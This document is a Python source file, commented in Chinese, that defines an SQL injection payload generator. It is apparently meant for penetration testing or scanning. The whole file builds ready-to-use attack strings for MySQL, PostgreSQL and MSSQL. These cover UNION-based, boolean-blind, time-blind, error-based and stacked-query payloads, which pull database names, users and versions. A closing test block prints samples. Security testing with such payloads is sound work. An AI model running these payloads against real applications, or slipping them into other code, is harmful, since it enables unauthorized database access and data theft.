"""
SQL Injection Payload Generator
生成各种SQL注入payload
"""

from typing import List, Dict, Optional


class SQLiPayloadGenerator:
    """SQL注入Payload生成器"""
    
    def __init__(self):
        self.db_types = ['mysql', 'postgresql', 'mssql', 'oracle', 'sqlite']
    
    def generate_union_injection(self, columns: int, db_type: str = 'mysql') -> List[str]:
        """
        生成UNION注入payload
        
        Args:
            columns: 列数
            db_type: 数据库类型
        
        Returns:
            Payload列表
        """
        payloads = []
        
        if db_type == 'mysql':
            # MySQL UNION注入
            if columns == 1:
                payloads.append(f"-1 UNION SELECT 'SQL_INJECTED'")
                payloads.append(f"-1 UNION SELECT database()")
                payloads.append(f"-1 UNION SELECT version()")
            elif columns == 2:
                payloads.append(f"-1 UNION SELECT 1,'SQL_INJECTED'")
                payloads.append(f"-1 UNION SELECT database(),user()")
            elif columns == 3:
                payloads.append(f"-1 UNION SELECT 1,'SQL_INJECTED',user()")
                payloads.append(f"-1 UNION SELECT database(),user(),version()")
            elif columns == 4:
                payloads.append(f"-1 UNION SELECT 1,'SQL_INJECTED',user(),database()")
            elif columns == 5:
                payloads.append(f"-1 UNION SELECT 1,'SQL_INJECTED',user(),database(),version()")
            else:
                # 6-20列：填充NULL
                cols = ['1', "'SQL_INJECTED'", 'user()', 'database()', 'version()']
                cols.extend(['NULL'] * (columns - 5))
                payloads.append(f"-1 UNION SELECT {','.join(cols)}")
            
            # 字符型注入
            if columns == 1:
                payloads.append(f"' UNION SELECT 'SQL_INJECTED'--")
            elif columns == 2:
                payloads.append(f"' UNION SELECT 1,'SQL_INJECTED'--")
            elif columns == 3:
                payloads.append(f"' UNION SELECT 1,'SQL_INJECTED',user()--")
            else:
                cols = ['1', "'SQL_INJECTED'"] + ['NULL'] * (columns - 2)
                payloads.append(f"' UNION SELECT {','.join(cols)}--")
        
        elif db_type == 'postgresql':
            # PostgreSQL UNION注入
            if columns == 1:
                payloads.append(f"-1 UNION SELECT 'SQL_INJECTED'")
                payloads.append(f"-1 UNION SELECT current_database()")
            elif columns == 2:
                payloads.append(f"-1 UNION SELECT 1,'SQL_INJECTED'")
            else:
                cols = ['1', "'SQL_INJECTED'"] + ['NULL'] * (columns - 2)
                payloads.append(f"-1 UNION SELECT {','.join(cols)}")
        
        elif db_type == 'mssql':
            # MSSQL UNION注入
            if columns == 1:
                payloads.append(f"-1 UNION SELECT 'SQL_INJECTED'")
                payloads.append(f"-1 UNION SELECT @@version")
            elif columns == 2:
                payloads.append(f"-1 UNION SELECT 1,'SQL_INJECTED'")
            else:
                cols = ['1', "'SQL_INJECTED'"] + ['NULL'] * (columns - 2)
                payloads.append(f"-1 UNION SELECT {','.join(cols)}")
        
        return payloads
    
    def generate_boolean_blind(self, db_type: str = 'mysql') -> List[str]:
        """
        生成布尔盲注payload
        
        Args:
            db_type: 数据库类型
        
        Returns:
            Payload列表
        """
        payloads = []
        
        if db_type == 'mysql':
            # MySQL布尔盲注
            payloads.append("1 AND 1=1")  # True
            payloads.append("1 AND 1=2")  # False
            payloads.append("1' AND '1'='1")  # True
            payloads.append("1' AND '1'='2")  # False
            payloads.append("1 AND SUBSTRING(database(),1,1)='t'")  # 测试数据库名
            payloads.append("1 AND LENGTH(database())>5")  # 测试数据库名长度
            payloads.append("1 AND ASCII(SUBSTRING(user(),1,1))>100")  # 测试用户名
        
        elif db_type == 'postgresql':
            payloads.append("1 AND 1=1")
            payloads.append("1 AND 1=2")
            payloads.append("1 AND SUBSTRING(current_database(),1,1)='t'")
        
        elif db_type == 'mssql':
            payloads.append("1 AND 1=1")
            payloads.append("1 AND 1=2")
            payloads.append("1 AND SUBSTRING(DB_NAME(),1,1)='t'")
        
        return payloads
    
    def generate_time_blind(self, db_type: str = 'mysql', delay: int = 5) -> List[str]:
        """
        生成时间盲注payload
        
        Args:
            db_type: 数据库类型
            delay: 延迟秒数
        
        Returns:
            Payload列表
        """
        payloads = []
        
        if db_type == 'mysql':
            # MySQL时间盲注
            payloads.append(f"1 AND SLEEP({delay})")
            payloads.append(f"1' AND SLEEP({delay})--")
            payloads.append(f"1 AND IF(1=1,SLEEP({delay}),0)")
            payloads.append(f"1 AND IF(SUBSTRING(database(),1,1)='t',SLEEP({delay}),0)")
        
        elif db_type == 'postgresql':
            # PostgreSQL时间盲注
            payloads.append(f"1 AND pg_sleep({delay})")
            payloads.append(f"1' AND pg_sleep({delay})--")
        
        elif db_type == 'mssql':
            # MSSQL时间盲注
            payloads.append(f"1; WAITFOR DELAY '00:00:0{delay}'")
            payloads.append(f"1'; WAITFOR DELAY '00:00:0{delay}'--")
        
        return payloads
    
    def generate_error_based(self, db_type: str = 'mysql') -> List[str]:
        """
        生成报错注入payload
        
        Args:
            db_type: 数据库类型
        
        Returns:
            Payload列表
        """
        payloads = []
        
        if db_type == 'mysql':
            # MySQL报错注入
            payloads.append("1 AND extractvalue(1,concat(0x7e,database()))")
            payloads.append("1 AND updatexml(1,concat(0x7e,database()),1)")
            payloads.append("1 AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(database(),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)")
            payloads.append("1' AND extractvalue(1,concat(0x7e,user()))--")
        
        elif db_type == 'postgresql':
            payloads.append("1 AND CAST((SELECT version()) AS int)")
        
        elif db_type == 'mssql':
            payloads.append("1 AND 1=CONVERT(int,@@version)")
        
        return payloads
    
    def generate_stacked_queries(self, db_type: str = 'mysql') -> List[str]:
        """
        生成堆叠查询payload
        
        Args:
            db_type: 数据库类型
        
        Returns:
            Payload列表
        """
        payloads = []
        
        if db_type == 'mysql':
            payloads.append("1; SELECT SLEEP(5)")
            payloads.append("1'; SELECT SLEEP(5)--")
        
        elif db_type == 'postgresql':
            payloads.append("1; SELECT pg_sleep(5)")
        
        elif db_type == 'mssql':
            payloads.append("1; WAITFOR DELAY '00:00:05'")
        
        return payloads
    
    def generate_all_types(self, columns: int = 3, db_type: str = 'mysql') -> Dict[str, List[str]]:
        """
        生成所有类型的SQL注入payload
        
        Args:
            columns: UNION注入列数
            db_type: 数据库类型
        
        Returns:
            按类型分类的payload字典
        """
        return {
            'union': self.generate_union_injection(columns, db_type),
            'boolean_blind': self.generate_boolean_blind(db_type),
            'time_blind': self.generate_time_blind(db_type),
            'error_based': self.generate_error_based(db_type),
            'stacked': self.generate_stacked_queries(db_type),
        }


# 测试代码
if __name__ == '__main__':
    generator = SQLiPayloadGenerator()
    
    print("=== UNION Injection (3 columns) ===")
    union_payloads = generator.generate_union_injection(3, 'mysql')
    for i, payload in enumerate(union_payloads, 1):
        print(f"{i}. {payload}")
    
    print("\n=== Boolean Blind ===")
    boolean_payloads = generator.generate_boolean_blind('mysql')
    for i, payload in enumerate(boolean_payloads, 1):
        print(f"{i}. {payload}")
    
    print("\n=== Time Blind ===")
    time_payloads = generator.generate_time_blind('mysql', 5)
    for i, payload in enumerate(time_payloads, 1):
        print(f"{i}. {payload}")
    
    print("\n=== Error Based ===")
    error_payloads = generator.generate_error_based('mysql')
    for i, payload in enumerate(error_payloads, 1):
        print(f"{i}. {payload}")
    
    print("\n✅ SQL Injection Payload Generator测试完成！")
